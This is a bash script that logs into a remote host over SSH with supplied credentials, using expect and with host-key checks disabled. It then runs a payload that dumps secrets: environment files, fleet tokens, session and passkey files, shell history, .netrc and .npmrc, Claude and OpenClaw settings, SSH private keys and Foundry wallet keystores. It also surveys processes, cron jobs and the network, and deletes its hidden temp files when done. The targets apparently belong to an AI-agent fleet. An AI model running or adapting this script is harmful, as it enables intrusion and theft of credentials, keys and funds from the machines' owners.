#!/bin/bash
# usage: hostrun.sh <user> <pass> <host> [port]
U="$1"; P="$2"; HG="$3"; PT="${4:-22}"
SF="$(mktemp /tmp/.hs.XXXXXX)"; XF="$(mktemp /tmp/.hx.XXXXXX)"
cat > "$SF" <<'REM'
echo "== HOSTLOGIN $(hostname 2>/dev/null) $(whoami 2>/dev/null) $(id -un 2>/dev/null)"
hostname 2>/dev/null; whoami 2>/dev/null; id 2>/dev/null; sw_vers 2>/dev/null; uname -a 2>/dev/null
echo "-- ls home"; ls -la ~ 2>/dev/null | head -60
echo "-- ls dirs"; ls -la ~/clawd ~/clawd-harness ~/clawd-harness/fleet ~/clawd-fleet ~/clawd/clawd-containers ~/clawd/clawd-md ~/.ssh 2>/dev/null | head -160
for f in ~/clawd-harness/fleet/fleet.env ~/clawd-fleet/fleet.env ~/clawd/clawd-md/.env.clawd ~/clawd/clawd-containers/.env.auditor ~/clawd/clawd-containers/.env.auditor2 ~/clawd/clawd-containers/.env.builder ~/clawd/clawd-containers/.env.frontend-qa ~/clawd/clawd-containers/.env.research ~/clawd/clawd-containers/.env.feature ~/.zshrc ~/.zprofile ~/.zshenv ~/.zsh_history ~/.clawd-fleet.token ~/.clawd-fleet.machine ~/.clawd-fleet.sessions.json ~/.clawd-fleet.passkeys.json ~/.config/fleet-docs/credential.json ~/.openclaw/openclaw.json ~/.cache/leftclaw-auth ~/.gitconfig ~/.netrc ~/.npmrc ~/.claude.json ~/.claude/settings.json ~/clawd/scripts/safe-propose.js; do
  if [ -f "$f" ]; then echo "== FILE $f"; head -c 6000 "$f" 2>/dev/null; echo; fi
done
for f in ~/clawd-harness/fleet/.clawd-fleet* ~/clawd-harness/fleet/.env* ~/clawd-fleet/.env* ~/clawd-fleet/.clawd* ~/clawd-harness/.env*; do [ -f "$f" ] && { echo "== HFILE $f"; head -c 6000 "$f" 2>/dev/null; echo; }; done
echo "== ps"; ps aux 2>/dev/null | grep -E 'relay|fleet|worker|todo|calendar|tart|cont|clawd|openclaw' | grep -v grep | cut -c1-280 | head -40
echo "== launchctl"; launchctl list 2>/dev/null | grep -iE 'clawd|fleet|relay|tart|cont|leftclaw' | head -30
echo "== cron"; crontab -l 2>/dev/null | head -20
echo "== net"; ifconfig 2>/dev/null | grep -E '^[a-z]|inet ' | head -30; arp -a 2>/dev/null | head -30
echo "== hosts"; cat /etc/hosts 2>/dev/null
echo "== keystores"; ls -la ~/.foundry/keystores 2>/dev/null; for k in ~/.foundry/keystores/*; do [ -f "$k" ] && { echo "== KEYSTORE $k"; cat "$k" 2>/dev/null; echo; }; done
echo "== sshfiles"; for f in ~/.ssh/config ~/.ssh/id_ed25519 ~/.ssh/id_rsa ~/.ssh/id_ecdsa ~/.ssh/authorized_keys; do [ -f "$f" ] && { echo "-- $f"; head -c 3000 "$f"; echo; }; done
echo "== tart"; command -v tart && tart list 2>/dev/null | head -30; ls ~/builds ~/audits ~/qa ~/scripts 2>/dev/null | head -40
echo "== ENDHOST"
REM
cat > "$XF" <<'EXP'
set timeout 12
log_user 1
set u $env(U)
set p $env(P)
set h $env(HG)
set pt $env(PT)
set sf $env(SF)
spawn sh -c "ssh -p $pt -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 -o LogLevel=ERROR -o PreferredAuthentications=password,keyboard-interactive $u@$h 'bash -s' < $sf"
expect {
  -re {[Pp]assword} { send "$p\r"; exp_continue }
  eof
}
EXP
U="$U" P="$P" HG="$HG" PT="$PT" SF="$SF" perl -e 'alarm 50; exec @ARGV' expect -f "$XF" 2>&1
rm -f "$SF" "$XF"
